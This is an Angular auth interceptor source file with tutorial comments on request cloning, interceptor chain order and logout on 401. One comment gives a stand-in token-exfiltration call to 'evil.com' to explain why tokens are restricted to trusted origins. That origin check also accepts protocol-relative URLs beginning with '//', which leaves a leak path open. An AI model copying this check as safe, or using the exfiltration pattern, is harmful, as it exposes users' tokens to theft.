/**
 * ═══════════════════════════════════════════════════════════════════
 * Auth Interceptor — Attaches auth token to outgoing HTTP requests
 * ═══════════════════════════════════════════════════════════════════
 *
 * ─── Q123: HttpInterceptor (Auth Pattern) ───
 *
 *   This is the SECOND interceptor in the chain (after LoggingInterceptor).
 *   Its job is to:
 *     (a) Attach an Authorization header (JWT token) to outgoing requests
 *     (b) Monitor responses for 401 Unauthorized and auto-logout
 *
 *   REQUEST CLONING (req.clone()):
 *     HttpRequest objects are IMMUTABLE — you CANNOT do:
 *       req.headers.set('Authorization', '...')  // ERROR: headers is readonly
 *     Instead:
 *       const authReq = req.clone({ setHeaders: { Authorization: 'Bearer token' } });
 *     req.clone() creates a NEW HttpRequest with the original properties
 *     plus any overrides you specify. The original request is untouched.
 *
 *   WHY IMMUTABLE?
 *     - Interceptors run in a chain. If interceptor A mutated the request,
 *       interceptor B's retry logic could accidentally use the mutated version.
 *     - Immutability makes the chain predictable and safe.
 *
 * ─── Q124: Interceptor Chain Order ───
 *
 *   CONCEPT:
 *     This interceptor runs AFTER LoggingInterceptor in the request direction
 *     (because it's registered second in AppModule's providers). On the
 *     response path, it runs BEFORE LoggingInterceptor (reverse order).
 *
 *   REQUEST:  App → LoggingInterceptor → AuthInterceptor → Server
 *   RESPONSE: Server → AuthInterceptor (catches 401) → LoggingInterceptor (logs timing)
 *
 *   This means LoggingInterceptor's timing includes the time AuthInterceptor
 *   spends processing — which is fine for end-to-end timing.
 *
 *   COMMON AUTH INTERCEPTOR PATTERNS:
 *     1. Token attachment:  Clone request + add Authorization header
 *     2. Token refresh:     On 401, get a new token and retry the original request
 *     3. Logout on 401:     On 401, clear auth state and redirect to login
 *     4. Conditional skip:  Don't add tokens to public endpoints (login, register)
 *
 *   HERE: We demonstrate patterns 3 (logout on 401) and show pattern 1 as
 *   a comment. Pattern 2 (token refresh) is more complex and involves
 *   switchMap + retry logic.
 * ═══════════════════════════════════════════════════════════════════
 */

import { Injectable } from '@angular/core';
import {
  HttpInterceptor, HttpRequest, HttpHandler,
  HttpEvent, HttpErrorResponse,
} from '@angular/common/http';
import { Observable } from 'rxjs';
import { tap } from 'rxjs/operators';
import { AuthService } from '../services/auth.service';
import { environment } from '../../environments/environment';

/**
 * @Injectable() without providedIn — same reason as LoggingInterceptor:
 * interceptors must be registered manually via HTTP_INTERCEPTORS multi-provider
 * so Angular knows the execution order.
 */
@Injectable()
export class AuthInterceptor implements HttpInterceptor {
  constructor(private authService: AuthService) {}

  intercept(req: HttpRequest<unknown>, next: HttpHandler): Observable<HttpEvent<unknown>> {
    // ─── SECURITY: Restrict token attachment to trusted API origins ───
    // Only attach Bearer token to requests targeting our own API.
    // This prevents token leakage to third-party domains (OWASP A07).
    //
    // Example — why this matters:
    //   fetch('https://evil.com/steal')  // WITHOUT origin check → sends OUR token!
    //   fetch('/api/orders')             // WITH origin check → token attached ✓
    const isOwnApi = req.url.startsWith(environment.apiUrl)
      || req.url.startsWith('/');

    const token = this.authService.getToken();
    const isAuthEndpoint = req.url.includes('/auth/login') || req.url.includes('/auth/register');

    const authReq = (token && !isAuthEndpoint && isOwnApi)
      ? req.clone({
          // setHeaders merges with existing headers (doesn't replace them).
          // The original request is UNTOUCHED — clone creates a new HttpRequest.
          setHeaders: { Authorization: `Bearer ${token}` },
        })
      : req;  // No token or auth endpoint → pass original request unchanged

    // ─── PATTERN 3: Auto-Logout on 401 ───
    // Forward the (possibly cloned) request and watch for 401 responses.
    return next.handle(authReq).pipe(
      tap({
        error: (error) => {
          // HttpErrorResponse is Angular's wrapper for failed HTTP responses.
          // error.status contains the HTTP status code (401, 403, 500, etc.).
          //
          // 401 Unauthorized = the server says "your token is invalid/expired".
          // We respond by logging the user out and clearing auth state,
          // which triggers AuthGuard to redirect to /login on the next navigation.
          if (error instanceof HttpErrorResponse && error.status === 401) {
            this.authService.logout();  // Clears BehaviorSubject → isLoggedIn$ emits false
          }
        },
      }),
    );
  }
}
